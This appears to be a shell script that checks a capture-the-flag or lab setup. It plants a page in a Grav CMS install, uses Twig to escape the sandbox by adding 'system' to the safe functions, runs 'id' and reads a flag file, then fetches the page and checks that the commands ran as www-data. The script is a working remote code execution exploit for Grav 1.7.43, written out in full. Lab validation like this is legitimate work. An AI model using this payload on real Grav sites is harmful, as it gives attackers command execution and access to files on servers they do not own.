#!/bin/sh
set -eu
: "${EXPECTED_WEB_FLAG:?EXPECTED_WEB_FLAG is required}"
page=/var/www/html/racers/user/pages/99.race-ci-rce
mkdir -p "$page"
cat > "$page/default.md" <<'EOF'
---
title: Race CI RCE Validation
process:
  twig: true
---

{% set arr = {'1':'system', '2':'foo'} %}
{{ var_dump(grav.twig.twig_vars['config'].set('system.twig.safe_functions', arr)) }}
{{ system('id; cat /var/lib/race/web.txt') }}
EOF
chown -R www-data:www-data "$page"
trap 'rm -rf "$page"' EXIT
body=$(curl -fsS "http://127.0.0.1/racers/race-ci-rce")
printf '%s' "$body" | grep -q 'uid=33(www-data)'
printf '%s' "$body" | grep -Fq "$EXPECTED_WEB_FLAG"
echo "PASS: Grav 1.7.43 Twig sandbox bypass executed as www-data and returned the Web Flag"
